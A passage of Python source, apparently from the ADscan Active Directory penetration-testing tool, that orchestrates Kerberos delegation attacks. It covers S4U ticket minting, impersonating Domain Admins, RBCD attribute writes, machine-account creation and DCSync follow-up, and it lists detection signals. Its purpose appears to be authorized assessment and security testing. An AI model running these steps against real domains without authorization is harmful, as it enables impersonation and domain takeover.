"""CLI orchestration for Kerberos delegation enumeration and exploitation.

This module keeps delegation *UI + reporting* logic out of the monolith.
The service layer performs the tool execution and basic parsing; this module:
- resolves workspace paths
- prints operation headers
- updates reports + telemetry
- renders Rich tables
- handles user prompts for enumeration and exploitation
"""

from __future__ import annotations

from adscan_internal.services.ledger_guard import ledger_or_warn

import os
import subprocess
from typing import Any, Protocol

from adscan_internal.principal_utils import normalize_machine_account
from adscan_internal import (
    print_error,
    print_info,
    print_info_debug,
    print_success,
    print_warning,
    telemetry,
)
from adscan_internal.cli.common import build_lab_event_fields
from adscan_internal.rich_output import (
    mark_sensitive,
    print_exception,
    print_panel,
)
from adscan_core.workspace_runtime_files import domain_ticket_file_path
from adscan_core.theme import (
    COLOR_AMBER,
    COLOR_CRIMSON,
    COLOR_SAGE,
)

from adscan_internal.services.machine_account_quota_state_service import (
    is_machine_account_quota_exhausted,
)


# ---------------------------------------------------------------------------
# Delegation-type pre-flight summaries
# ---------------------------------------------------------------------------
#
# Each entry maps a normalised delegation kind to: the plain-English vector
# description, what AD writes the exploit will perform, the OPSEC signals,
# and the "Next" follow-up move. These power _delegation_preflight_panel()
# so every exploit prompt explains itself rather than asking "yes/no?"
# behind a single-line jargon string.
_DELEGATION_PROFILES: dict[str, dict[str, object]] = {
    "unconstrained": {
        "title": "Unconstrained delegation, ticket capture",
        "vector": (
            "When the target service authenticates to a host trusting this "
            "principal for unconstrained delegation, the host receives the "
            "client's TGT in memory. Capturing that TGT yields full "
            "impersonation of the original client."
        ),
        "ad_changes": [
            "No persistent AD writes; capture is in-memory on the host.",
            "Optional coercion to force a privileged client to authenticate.",
        ],
        "opsec": [
            "Event 4768 / 4769 on the KDC when the forwarded TGT is reused.",
            "MDI rule 'Suspected use of forged Kerberos ticket' on misuse.",
        ],
        "next": "Forge a silver / golden ticket from the captured TGT.",
    },
    "constrained": {
        "title": "Constrained delegation, S4U2Self + S4U2Proxy",
        "vector": (
            "The principal can request service tickets for any user on the "
            "configured allowed SPNs (msDS-AllowedToDelegateTo). With "
            "protocol transition (TRUSTED_TO_AUTH_FOR_DELEGATION), the "
            "S4U2Self step does not require the user's authenticator."
        ),
        "ad_changes": [
            "No AD writes during exploitation, just S4U requests to the KDC.",
            "Service ticket cached locally and persisted in the workspace.",
        ],
        "opsec": [
            "Event 4769 on the KDC carrying ticket option 0x40810000.",
            "MDI 'Suspected identity theft (pass-the-ticket)' if reused widely.",
        ],
        "next": "Use the cached service ticket against the allowed SPN.",
    },
    "rbcd": {
        "title": "Resource-Based Constrained Delegation (RBCD)",
        "vector": (
            "Writing msDS-AllowedToActOnBehalfOfOtherIdentity on the target "
            "computer allows the actor machine account to impersonate any "
            "principal to that target. S4U2Self + S4U2Proxy then mints a "
            "service ticket as a privileged user."
        ),
        "ad_changes": [
            "LDAP write on msDS-AllowedToActOnBehalfOfOtherIdentity on the target.",
            "Optional: SAMR creation of a new machine account when MAQ > 0.",
        ],
        "opsec": [
            "Event 5136 on the PDC for the SD modification on the target.",
            "Event 4741 if a new machine account is created via SAMR.",
            "MDI rule 'Suspicious modification of an attribute' on RBCD writes.",
        ],
        "next": "Run S4U2Self + S4U2Proxy with the actor machine account.",
    },
}


def _normalize_delegation_kind(raw: str) -> str:
    value = (raw or "").strip().lower()
    if "unconstrained" in value:
        return "unconstrained"
    if "rbcd" in value or "resource" in value or "based" in value:
        return "rbcd"
    if "constrained" in value:
        return "constrained"
    return value or "constrained"


def _print_delegation_preflight_panel(
    *,
    delegation_kind: str,
    marked_username: str,
    marked_target: str,
) -> None:
    """Render the pre-flight context panel for a delegation exploit prompt.

    The panel always renders before a Confirm.ask, so the operator sees the
    vector, planned AD changes, OPSEC signals, and the Next step before
    deciding. Falls back to a single warning line if the kind is unknown.
    """
    profile = _DELEGATION_PROFILES.get(_normalize_delegation_kind(delegation_kind))
    if profile is None:
        print_warning(
            f"Delegation exploit available for {marked_target} via {marked_username}."
        )
        return

    body_lines: list[str] = []
    body_lines.append(f"[bold]Principal:[/bold] {marked_username}")
    body_lines.append(f"[bold]Target:[/bold]    {marked_target}")
    body_lines.append("")
    body_lines.append("[bold]Why it works[/bold]")
    body_lines.append(f"  {profile['vector']}")
    body_lines.append("")
    body_lines.append("[bold]Planned AD changes[/bold]")
    for item in profile["ad_changes"]:  # type: ignore[index]
        body_lines.append(f"  - {item}")
    body_lines.append("")
    body_lines.append("[bold]Detection signals[/bold]")
    for item in profile["opsec"]:  # type: ignore[index]
        body_lines.append(f"  ! {item}")
    body_lines.append("")
    body_lines.append(f"[bold]Next:[/bold] {profile['next']}")

    # RBCD is the least-noisy of the three, render it in amber; the other two
    # leave clear ticket-issue trails on the KDC, render them in crimson to
    # match the "louder" detection footprint.
    border = COLOR_AMBER if _normalize_delegation_kind(delegation_kind) == "rbcd" else COLOR_CRIMSON
    print_panel(
        "\n".join(body_lines),
        title=f"[bold {border}]{profile['title']}[/bold {border}]",
        border_style=border,
        expand=False,
    )


def _print_s4u_success_panel(
    *,
    delegation_kind: str,
    marked_impersonated: str,
    marked_target: str,
    marked_ticket_path: str,
    next_hint: str,
) -> None:
    """Verdict-first success panel for an S4U-derived service ticket."""
    kind = _normalize_delegation_kind(delegation_kind)
    headline = {
        "unconstrained": "Unconstrained delegation, TGT captured",
        "constrained": "Constrained delegation, service ticket minted",
        "rbcd": "RBCD service ticket minted",
    }.get(kind, "Delegation service ticket minted")
    body = (
        f"[bold {COLOR_SAGE}]✓ {headline}[/bold {COLOR_SAGE}]\n\n"
        f"[bold]Impersonated:[/bold]  {marked_impersonated}\n"
        f"[bold]Target SPN:[/bold]    {marked_target}\n"
        f"[bold]Ticket cache:[/bold]  {marked_ticket_path}\n\n"
        f"[bold]Next:[/bold] {next_hint}"
    )
    print_panel(
        body,
        title=f"[bold {COLOR_SAGE}]Delegation success[/bold {COLOR_SAGE}]",
        border_style=COLOR_SAGE,
        expand=False,
    )


def delegation_failure_notes(
    outcome: object, *, protocol_transition: bool | None = None
) -> dict[str, str]:
    """Return the cause notes a failed S4U delegation step records.

    The one writer of a delegation step's failure cause, for every caller of
    the native S4U helper. ``error`` is what the domain controller / library
    answered (raw, so the resolver and the unexplained-cause signature see it);
    ``error_code`` is the canonical code from the failure-explanation SSOT
    (:func:`delegation_failure_code`), present only when recognised so no cause
    is invented.
    """
    from adscan_core.reporting.execution_failure_explanations import (  # noqa: PLC0415
        delegation_failure_code,
    )

    detail = str(
        getattr(outcome, "error_detail", None)
        or getattr(outcome, "error_message", None)
        or ""
    ).strip()
    known = str(getattr(outcome, "error_code", None) or "").strip()
    code = delegation_failure_code(
        known, detail, protocol_transition=protocol_transition
    )
    notes: dict[str, str] = {}
    if detail:
        notes["error"] = detail
    if code:
        notes["error_code"] = code
    return notes


def _delegation_failure_reason_and_hint(message: str, code: str | None) -> tuple[str, str]:
    """Return the panel's reason and hint, worded by the explanation SSOT when known."""
    from adscan_core.reporting.execution_failure_explanations import (  # noqa: PLC0415
        explain_by_code,
    )

    explanation = explain_by_code(code) if code else None
    if explanation is None:
        return message, _map_delegation_failure_hint(message)
    return (
        f"{explanation.headline} {explanation.detail} ({explanation.code})",
        explanation.next_step,
    )


def _map_delegation_failure_hint(message: str) -> str:
    """Map a raw S4U / RBCD failure message to a short actionable hint."""
    lowered = (message or "").lower()
    if not lowered:
        return "Inspect the workspace log for the underlying Kerberos error."
    if "not_for_user" in lowered or "kdc_err_badoption" in lowered:
        return (
            "Likely cause: target service is in Protected Users or "
            "msDS-AllowedToDelegateTo / RBCD attribute does not include it."
        )
    if "logon_denied" in lowered or "sec_e_logon_denied" in lowered:
        return (
            "Likely cause: Kerberos ticket SPN mismatch. Confirm the target "
            "FQDN matches the SPN and that DNS resolves correctly."
        )
    if "skew" in lowered:
        return (
            "Likely cause: clock skew with the KDC. Run the time-sync flow "
            "and retry."
        )
    if "etype" in lowered or "encryption" in lowered:
        return (
            "Likely cause: AES-only KDC or RC4 disabled. Re-run with the "
            "AES key (posture detection should pick this up automatically)."
        )
    if "access" in lowered and "deni" in lowered:
        return (
            "Likely cause: the principal does not actually hold the "
            "delegation rights at runtime. Re-run the LDAP collector."
        )
    return "Inspect the workspace log for the underlying Kerberos error."


# ---------------------------------------------------------------------------


class DelegationShell(Protocol):
    """Minimal shell surface used by the delegation controller."""

    console: object
    domains: list[str]
    domains_dir: str
    domain: str | None
    type: str | None
    auto: bool
    scan_mode: str | None
    current_workspace_dir: str | None
    domains_data: dict
    impacket_scripts_dir: str | None
    command_runner: object
    license_mode: object

    def _get_workspace_cwd(self) -> str: ...

    def _get_lab_slug(self) -> str | None: ...

    def build_auth_impacket_no_host(
        self, username: str, password: str, domain: str, kerberos: bool = True
    ) -> str: ...

    def check_maq(self, domain: str, username: str, password: str) -> int: ...

    def get_delegatable_privileged_user(self, domain: str) -> str | None: ...

    def is_computer_dc(self, domain: str, hostname: str) -> bool: ...


    def update_report_field(self, domain: str, field: str, value: object) -> None: ...

    def run_command(
        self, command: str, *, timeout: int | None = None, **kwargs
    ) -> subprocess.CompletedProcess[str] | None: ...

    def ask_for_dcsync(self, domain: str, username: str, ticket: str) -> None: ...

    def dcsync(self, domain: str, username: str, ticket: str) -> None: ...

    def add_credential(
        self,
        domain: str,
        user: str,
        cred: str,
        host: str | None = None,
        service: str | None = None,
        skip_hash_cracking: bool = False,
        pdc_ip: str | None = None,
        source_steps: list[object] | None = None,
        prompt_for_user_privs_after: bool = True,
        skip_user_privs_enumeration: bool = False,
        verify_credential: bool = True,
        verify_local_credential: bool = True,
        prompt_local_reuse_after: bool = True,
        ui_silent: bool = False,
        ensure_fresh_kerberos_ticket: bool = True,
        force_authenticated_enumeration: bool = False,
        prompt_when_already_authenticated: bool = False,
        allow_empty_credential: bool = False,
        trusted_manual_validation: bool = False,
    ) -> None: ...


def _run_s4u_native(
    shell: DelegationShell,
    *,
    domain: str,
    username: str,
    password: str,
    impersonate_user: str,
    service_spn: str,
    ccache_output_path: str,
) -> object:
    """Run native S4U (S4U2Self + S4U2Proxy) via kerbad. Raises on failure."""
    from adscan_internal.services.exploitation.delegation_native import (  # noqa: PLC0415
        run_s4u_get_st_native,
    )
    domain_info = shell.domains_data.get(domain) or {}
    kdc_ip = str(domain_info.get("pdc") or "").strip()
    if not kdc_ip:
        raise RuntimeError(f"No PDC IP found for domain {domain!r}; cannot run S4U.")
    nt_hash: str | None = None
    plain_password = password
    if (
        password
        and len(password) == 32
        and all(c in "0123456789abcdefABCDEF" for c in password)
    ):
        nt_hash = password
        plain_password = ""
    return run_s4u_get_st_native(
        domain=domain,
        kdc_ip=kdc_ip,
        username=username,
        password=plain_password,
        nt_hash=nt_hash,
        impersonate_user=impersonate_user,
        service_spn=service_spn,
        ccache_output_path=ccache_output_path,
    )


def select_delegation_impersonation(
    shell: DelegationShell,
    domain: str,
    *,
    target: str = "",
    purpose: str = "Kerberos delegation impersonation",
) -> str | None:
    """Pick who a delegation step impersonates, through the ONE selector.

    ``target`` is the delegation target (an SPN or a host name). On a domain
    controller its own machine account is the default; on a member, an eligible
    Domain Admin (``services.st_impersonation``). Without a target there is no
    host to judge and an eligible Domain Admin is picked. ``None`` when nothing
    is eligible: the reason is on the selection
    (``st_impersonation.last_selection``), and the caller stops.
    """
    from adscan_internal.services.st_impersonation import (  # noqa: PLC0415
        select_st_impersonation_principal,
    )

    host = str(target or "").strip()
    if "/" in host:
        host = host.split("/", 1)[1].split("/", 1)[0].split(":", 1)[0]
    host = host.rstrip(".")
    target_is_dc = False
    target_samname = ""
    excluded: set[str] = set()
    if host:
        target_samname = host.split(".", 1)[0].rstrip("$").upper() + "$"
        try:
            from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
                logon_denied_principals_for_host,
            )
            from adscan_internal.services.domain_controller_classifier import (  # noqa: PLC0415
                is_dc_host,
            )

            target_is_dc = bool(
                is_dc_host(host=host, domains_data=shell.domains_data, domain=domain)
            )
            excluded = set(
                logon_denied_principals_for_host(shell.domains_data, domain, host=host)
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
    return select_st_impersonation_principal(
        shell,
        domain=domain,
        target_samname=target_samname,
        target_is_dc=target_is_dc,
        purpose=purpose,
        prompt_title=(
            f"Impersonation target for delegation to {target_samname}"
            if target_samname
            else "Impersonation target for delegation"
        ),
        excluded=excluded,
    ).principal


def _no_impersonation_principal_notes(shell: DelegationShell) -> dict[str, str]:
    """Step notes for a delegation that found nobody it may impersonate."""
    from adscan_core.reporting.attack_step_reason_codes import (  # noqa: PLC0415
        REASON_CODE_KEY,
        ReasonCode,
    )
    from adscan_internal.services.st_impersonation import last_selection  # noqa: PLC0415

    selection = last_selection(shell)
    reason = str(getattr(selection, "reason", "") or "") or (
        "no principal can be impersonated on this target"
    )
    return {
        REASON_CODE_KEY: ReasonCode.NO_IMPERSONATION_PRINCIPAL.value,
        "error": reason,
    }


def exploit_delegation_constrained(
    shell: DelegationShell,
    domain: str,
    username: str,
    password: str,
    delegation_to: str,
    *,
    chain_dcsync_followup: bool = True,
    protocol_transition: bool | None = None,
) -> None:
    """Run the S4U2Self + S4U2Proxy chain of a constrained delegation.

    ``protocol_transition`` is what the directory records for the delegating
    account (``TrustedToAuthForDelegation``, stamped on the ``AllowedToDelegate``
    edge); ``None`` when unknown. It does not change what is sent: it lets a
    refusal be recorded with its real cause (a Kerberos-only delegation).
    """
    from adscan_internal.rich_output import mark_sensitive

    try:
        target_host = (
            delegation_to.split("/")[1] if "/" in delegation_to else delegation_to
        )
        target_user = select_delegation_impersonation(
            shell,
            domain,
            target=delegation_to,
            purpose="Constrained delegation impersonation (S4U)",
        )
        marked_target_host = mark_sensitive(target_host, "hostname")
        if not target_user:
            # Nobody may be impersonated on this target: stop with the precise
            # reason, never request a ticket for a guessed name.
            notes = _no_impersonation_principal_notes(shell)
            if hasattr(shell, "_update_active_attack_graph_step_status"):
                try:
                    shell._update_active_attack_graph_step_status(  # type: ignore[attr-defined]
                        domain=domain,
                        status="failed",
                        notes={"target_host": target_host, **notes},
                    )
                except Exception as exc:  # noqa: BLE001
                    telemetry.capture_exception(exc)
                    print_exception(exception=exc)
            print_warning(
                f"Constrained delegation against {marked_target_host} did not run: "
                f"{notes['error']}."
            )
            return

        print_info(f"Exploiting constrained delegation against {marked_target_host}")

        try:
            properties = {
                "delegation_type": "constrained_protocol_transition",
                "scan_mode": getattr(shell, "scan_mode", None),
                "auth_type": shell.domains_data[domain].get("auth", "unknown"),
                "workspace_type": shell.type,
                "auto_mode": shell.auto,
            }
            properties.update(build_lab_event_fields(shell=shell, include_slug=True))
            telemetry.capture("delegation_exploitation_started", properties)
        except Exception as e:
            telemetry.capture_exception(e)
            print_exception(exception=e)

        # Native S4U: kerbad handles the S4U2Self+S4U2Proxy chain, including
        # protocol-transition branching when TRUSTED_TO_AUTH is set.
        # The domain's kerberos/tickets directory: in memory on the appliance
        # (workspace sealing), never at the workspace root.
        ccache_path = domain_ticket_file_path(
            shell._get_workspace_cwd(), domain, f"{target_user}@{target_host}.{domain}.ccache"
        )
        native = _run_s4u_native(
            shell,
            domain=domain,
            username=username,
            password=password,
            impersonate_user=target_user or "",
            service_spn=delegation_to,
            ccache_output_path=ccache_path,
        )
        _handle_constrained_native_result(
            shell,
            native,
            domain=domain,
            target_host=target_host,
            target_user=target_user or "",
            service_spn=delegation_to,
            owner_principal=username,
            chain_dcsync_followup=chain_dcsync_followup,
            protocol_transition=protocol_transition,
        )

    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error exploiting constrained delegation.")
        print_exception(show_locals=False, exception=e)


def _persist_service_ticket_after_s4u(
    shell: DelegationShell,
    *,
    domain: str,
    ccache_path: str,
    kind: str,
    owner_principal: str,
    impersonated_user: str,
    spn: str,
    target_host: str,
) -> Any:
    """Register an S4U-derived service ticket in ``domains_data["service_tickets"]``.

    Returns the seam's outcome: the ticket is presented to ``target_host`` there,
    and a caller must fail its step when the host rejected it
    (``outcome.rejected``), never report the mint as proven on its own.

    Service tickets produced by RBCD or constrained-delegation flows must
    NOT be stored in ``kerberos_tickets``: they are not TGTs. This is a thin
    wrapper over the shared :func:`persist_service_ticket` helper (single
    source of truth, shared with the RBCD chain) which parses the resulting
    ccache, extracts the issuance / expiry timestamps and persists a
    structured record so follow-up steps can locate the ticket by SPN/host
    instead of walking workspace files.

    Failures are logged at debug level and swallowed inside the shared helper:
    missing persistence is a soft loss (the ccache file is still on disk), not
    worth aborting an otherwise successful exploitation.
    """
    from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
        persist_service_ticket,
    )

    return persist_service_ticket(
        getattr(shell, "domains_data", {}),
        domain=domain,
        ccache_path=ccache_path,
        kind=kind,
        owner_principal=owner_principal,
        impersonated_user=impersonated_user,
        spn=spn,
        target_host=target_host,
        shell=shell,
    )


def _ticket_rejected_notes(outcome: object) -> dict[str, object]:
    """Step notes for a minted ticket the target host refused (one shape for every flow)."""
    from adscan_core.reporting.attack_step_reason_codes import (  # noqa: PLC0415
        REASON_CODE_KEY,
        ReasonCode,
    )

    return {
        REASON_CODE_KEY: ReasonCode.AUTH_FAILED.value,
        "reason": "service_ticket_rejected_by_target",
        "error": outcome.rejection_sentence(),  # type: ignore[attr-defined]
    }


def _selection_notes_for(shell: DelegationShell, impersonated: str) -> dict[str, object]:
    """Who the step acted as, from the selector, when it names ``impersonated``."""
    from adscan_internal.services.st_impersonation import last_selection  # noqa: PLC0415

    selection = last_selection(shell)
    if selection is None or not impersonated:
        return {}
    if str(selection.principal or "").strip().lower() != str(impersonated).strip().lower():
        return {}
    return selection.as_notes()


def _handle_constrained_native_result(
    shell: DelegationShell,
    result: object,
    *,
    domain: str,
    target_host: str,
    target_user: str,
    service_spn: str = "",
    owner_principal: str = "",
    chain_dcsync_followup: bool = True,
    protocol_transition: bool | None = None,
) -> None:
    # ``chain_dcsync_followup`` is the single-responsibility gate: during
    # attack-PATH execution it MUST be False — DCSync is its own graph edge that
    # the path runner executes as the next step, so chaining it here would
    # double-execute it (and the internal call resolves the ambient ccache, not
    # the just-minted service ticket). Standalone/manual delegation keeps the
    # convenience followup (default True).
    from adscan_internal.rich_output import mark_sensitive

    persistence = None
    if result.success and result.ticket_path:
        # The seam presents the ticket to the target host before storing it. The
        # step is proven by the host's answer, not by the KDC issuing a ticket:
        # a delegated service name registered on another account yields a ticket
        # the named host cannot read.
        persistence = _persist_service_ticket_after_s4u(
            shell,
            domain=domain,
            ccache_path=result.ticket_path,
            kind="constrained_delegation",
            owner_principal=owner_principal,
            impersonated_user=target_user,
            spn=service_spn,
            target_host=target_host,
        )
    if persistence is not None and persistence.rejected:
        rejection_notes = _ticket_rejected_notes(persistence)
        if hasattr(shell, "_update_active_attack_graph_step_status"):
            try:
                shell._update_active_attack_graph_step_status(  # type: ignore[attr-defined]
                    domain=domain,
                    status="failed",
                    notes={
                        "target_host": target_host,
                        "impersonated": target_user,
                        **rejection_notes,
                    },
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        print_warning(
            f"Constrained delegation did not complete: {rejection_notes['error']}."
        )
        return
    if result.success:
        marked_target_host = mark_sensitive(target_host, "hostname")
        if hasattr(shell, "_update_active_attack_graph_step_status"):
            try:
                shell._update_active_attack_graph_step_status(  # type: ignore[attr-defined]
                    domain=domain,
                    status="success",
                    notes={
                        "target_host": target_host,
                        "impersonated": target_user,
                        **_selection_notes_for(shell, target_user),
                    },
                )
            except Exception as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        try:
            telemetry.capture(
                "delegation_exploitation_success",
                {
                    "delegation_type": "constrained_protocol_transition",
                    "ticket_obtained": result.ticket_path is not None,
                    "target_is_dc": shell.is_computer_dc(domain, target_host),
                    "scan_mode": getattr(shell, "scan_mode", None),
                    "auth_type": shell.domains_data[domain].get("auth", "unknown"),
                    "workspace_type": shell.type,
                    "auto_mode": shell.auto,
                },
            )
        except Exception as e:
            telemetry.capture_exception(e)
            print_exception(exception=e)
        if result.ticket_path:
            target_is_dc = shell.is_computer_dc(domain, target_host)
            next_hint = (
                "Run DCSync with this ticket to dump replication secrets."
                if target_is_dc
                else f"Use the ticket against {target_host} with the allowed SPN."
            )
            _print_s4u_success_panel(
                delegation_kind="constrained",
                marked_impersonated=mark_sensitive(target_user, "user"),
                marked_target=mark_sensitive(service_spn or target_host, "service"),
                marked_ticket_path=mark_sensitive(result.ticket_path, "path"),
                next_hint=next_hint,
            )
            if target_is_dc and chain_dcsync_followup:
                shell.dcsync(domain, target_user, result.ticket_path)
        else:
            # Native call returned success but no ticket was produced; this is
            # rare but not impossible (in-memory cache only). Keep the legacy
            # one-liner so the audit log carries a marker.
            print_success(f"Command executed successfully on {marked_target_host}.")
    else:
        failure_notes = delegation_failure_notes(
            result, protocol_transition=protocol_transition
        )
        if hasattr(shell, "_update_active_attack_graph_step_status"):
            try:
                shell._update_active_attack_graph_step_status(  # type: ignore[attr-defined]
                    domain=domain,
                    status="failed",
                    notes={
                        "target_host": target_host,
                        "impersonated": target_user,
                        **failure_notes,
                    },
                )
            except Exception as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        error_message = str(result.error_message or "unknown error")
        reason_line, hint = _delegation_failure_reason_and_hint(
            error_message, failure_notes.get("error_code")
        )
        print_panel(
            (
                f"[bold {COLOR_CRIMSON}]✗ Constrained delegation failed[/bold {COLOR_CRIMSON}]\n\n"
                f"[bold]Reason:[/bold] {reason_line}\n"
                f"[bold]Hint:[/bold]   {hint}"
            ),
            title=f"[bold {COLOR_CRIMSON}]Delegation failed[/bold {COLOR_CRIMSON}]",
            border_style=COLOR_CRIMSON,
            expand=False,
        )



def add_computer_to_domain(
    shell: DelegationShell,
    domain: str,
    computer_name: str,
    computer_pass: str,
    username: str,
    password: str,
):
    """Get a computer account the RBCD route controls, through the provisioning SSOT.

    Routed through ``acquire_controlled_machine_account`` like every other
    creator: the actor's capacity is re-read, the retained account is reused
    under ``retain_one``, and a created account is recorded in the ledger and
    the managed registry there. ``computer_name`` / ``computer_pass`` are what
    a NEW account is created with.

    Returns:
        The :class:`MachineAccountLease` (truthy) on success; its
        ``sam_account_name`` / ``password`` may differ from the requested ones
        when the retained account was reused. ``False`` on failure.
    """
    try:
        if domain not in shell.domains:
            marked_target_domain = mark_sensitive(domain, "domain")
            print_error(
                f"Domain '{marked_target_domain}' is not configured. Please add or select a valid domain."
            )
            return None

        inventory = _load_ip_hostname_inventory(shell, domain)
        lease = _acquire_machine_account(
            shell,
            domain=domain,
            username=username,
            password=password,
            computer_name=computer_name,
            computer_password=computer_pass,
            ip_hostname_inventory=inventory,
        )

        if lease is not None:
            machine_account = normalize_machine_account(
                str(getattr(lease, "sam_account_name", "") or computer_name)
            )
            machine_secret = str(getattr(lease, "password", "") or computer_pass)
            if getattr(lease, "created", True):
                print_success(f"Computer {machine_account} added successfully")
                _inject_new_machine_primary_group(
                    shell, domain=domain, machine_account=machine_account, username=username
                )
            elif getattr(lease, "owned", False):
                # Nothing was created: a computer account the assessment already
                # controls is reused, its secret already stored, so we do not
                # re-register the credential.
                print_info(
                    "Reusing a computer account the assessment already controls, "
                    f"{mark_sensitive(machine_account, 'user')}."
                )
                return lease
            else:
                print_info(
                    "Reusing the retained ADscan computer account "
                    f"{mark_sensitive(machine_account, 'user')} (retain_one policy)."
                )
            try:
                shell.add_credential(
                    domain,
                    machine_account,
                    machine_secret,
                    prompt_for_user_privs_after=False,
                    skip_user_privs_enumeration=True,
                    ui_silent=True,
                    ensure_fresh_kerberos_ticket=True,
                    force_authenticated_enumeration=False,
                    prompt_when_already_authenticated=False,
                    credential_origin="machine_account",
                )
            except Exception as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
                marked_machine = mark_sensitive(machine_account, "user")
                print_warning(
                    "The computer account is available, but ADscan could not "
                    f"persist the machine credential bootstrap for {marked_machine}."
                )
            return lease
        if is_machine_account_quota_exhausted(shell, domain=domain, username=username):
            marked_user = mark_sensitive(username, "user")
            marked_domain = mark_sensitive(domain, "domain")
            print_warning(
                "MachineAccountQuota exhausted for the current actor: "
                f"{marked_user} can no longer create additional machine accounts in {marked_domain}."
            )
        print_error("Error adding computer: no computer account could be obtained.")
        return False

    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error adding computer.")
        print_exception(show_locals=False, exception=e)
        return False


def _inject_new_machine_primary_group(
    shell: DelegationShell, *, domain: str, machine_account: str, username: str
) -> None:
    """Record a new machine account's Domain Computers membership in the snapshot.

    Windows assigns primaryGroupID=515 (Domain Computers) to every new computer
    account, known by construction, so no LDAP round trip is needed. Without it
    every later attack-path render falls back to LDAP queries that return 0
    results (a computer's primaryGroupID is not in the ``member`` attribute the
    IN_CHAIN matching rule traverses).
    """
    try:
        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
            add_runtime_computer_group_membership,
        )

        add_runtime_computer_group_membership(
            shell,
            domain,
            computer_name=machine_account,
            group_rid=515,
            source="adscan_addcomputer_native",
            evidence={
                "primary_group_rid": 515,
                "creation_method": "samr_create_user2",
                "actor_username": username,
            },
            origin_kind="machine_account_creation",
            origin_technique="addcomputer_samr",
            origin_relation="AddComputer",
            cleanup_behavior="remove_directory_and_runtime",
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_machine = mark_sensitive(machine_account, "user")
        print_info_debug(
            "[delegations] failed to inject primary-group membership for "
            f"{marked_machine}: {type(exc).__name__}: {exc}"
        )


def _acquire_machine_account(
    shell: DelegationShell,
    *,
    domain: str,
    username: str,
    password: str,
    computer_name: str,
    computer_password: str,
    ip_hostname_inventory: dict | None = None,
):
    """The provisioning SSOT for the authenticated RBCD delegate (patchable seam).

    A durable delegate: kept for the rest of the session and resolved at
    workspace exit (``operator_confirmed``), or kept as THE retained account
    under ``retain_one``.
    """
    from adscan_internal.services.ldap_transport_service import (  # noqa: PLC0415
        build_ldap_config_for_domain,
    )
    from adscan_internal.services.machine_account_provisioning_service import (  # noqa: PLC0415
        acquire_controlled_machine_account,
    )

    ldap_config = build_ldap_config_for_domain(
        shell.domains_data,
        domain,
        username=username,
        password=password,
        use_ldaps=True,
        ip_hostname_inventory=ip_hostname_inventory,
    )
    return acquire_controlled_machine_account(
        shell,
        domain=domain,
        actor_ldap_config=ldap_config,
        actor_username=username,
        purpose="rbcd_delegate",
        method="Machine account created for resource-based constrained delegation",
        computer_name=str(computer_name or "").rstrip("$") or None,
        password=computer_password or None,
    )


def _record_rbcd_delegation_added(
    shell: DelegationShell,
    *,
    domain: str,
    target: str,
    outcome,
    exec_username: str,
    intent: Any = None,
) -> str | None:
    """Record an RBCD delegation ADscan wrote, in the relay path's ledger shape.

    The prior security descriptor travels in ``detail`` so the exit revert
    restores the attribute byte for byte (or clears it when it was unset).
    Only called when ADscan actually wrote it: a pre-existing delegation is
    never recorded and therefore never removed.
    """
    ledger = ledger_or_warn(shell)
    if ledger is None:
        return None
    from adscan_internal.services.environment_change_ledger import (  # noqa: PLC0415
        CHANGE_CLASS_OPERATOR_CONFIRMED,
    )

    prior_sd_hex = getattr(outcome, "prior_sd_hex", None)
    detail = {
        "target_dn": getattr(outcome, "target_dn", None),
        "actor_sid": getattr(outcome, "actor_sid", None),
        "prior_attribute_empty": not prior_sd_hex,
        "prior_sd_hex": prior_sd_hex,
        "prior_sd_hex_present": bool(prior_sd_hex),
        "exec_username": exec_username,
        "executor_username": exec_username,
        "executor_auth_domain": domain,
    }
    try:
        if intent is not None and not intent.settled and intent.change_id:
            # Recorded before the write (write-ahead): settle that record.
            return intent.applied(detail=detail)
        return ledger.register_change(
            kind="rbcd_delegation_added",
            domain=domain,
            target=target,
            detail=detail,
            method="msDS-AllowedToActOnBehalfOfOtherIdentity write (RBCD)",
            change_class=CHANGE_CLASS_OPERATOR_CONFIRMED,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return None


def _load_ip_hostname_inventory(shell, domain: str) -> dict | None:
    """Load the workspace IP->hostname inventory for one domain, if available."""
    workspace_dir = getattr(shell, "current_workspace_dir", None) or ""
    domains_dir = getattr(shell, "domains_dir", None) or ""
    if not workspace_dir or not domains_dir:
        return None
    try:
        from adscan_internal.services.kerberos_hostname_inventory import (  # noqa: PLC0415
            load_workspace_ip_hostname_inventory,
        )

        return load_workspace_ip_hostname_inventory(
            workspace_dir=workspace_dir,
            domains_dir=domains_dir,
            domain=domain,
        )
    except Exception:
        return None


def set_rbcd_delegation(
    shell: DelegationShell,
    domain: str,
    computer_name: str,
    target: str,
    computer_pass: str,
    username: str,
    password: str,
) -> bool:
    """Configures RBCD for the created computer."""
    try:
        _ = computer_pass  # reserved for future reuse/cleanup flows
        from adscan_internal.services.exploitation.delegation_native import (
            run_rbcd_write_native,
        )

        from adscan_internal.services.environment_change_ledger import (  # noqa: PLC0415
            CHANGE_CLASS_OPERATOR_CONFIRMED,
        )
        from adscan_internal.services.write_intent import (  # noqa: PLC0415
            directory_write_intent,
        )

        inventory = _load_ip_hostname_inventory(shell, domain)
        with directory_write_intent(
            shell,
            kind="rbcd_delegation_added",
            domain=domain,
            target_domain=domain,
            target=target,
            exec_username=username,
            exec_password=password,
            method="msDS-AllowedToActOnBehalfOfOtherIdentity write (RBCD)",
            change_class=CHANGE_CLASS_OPERATOR_CONFIRMED,
            queue_cleanup=False,
        ) as rbcd_intent:
            outcome = run_rbcd_write_native(
                domain=domain,
                domains_data=shell.domains_data,
                ip_hostname_inventory=inventory,
                username=username,
                password=password,
                target_computer=target,
                actor_computer=computer_name,
            )

        if outcome.success:
            if outcome.already_had_delegation:
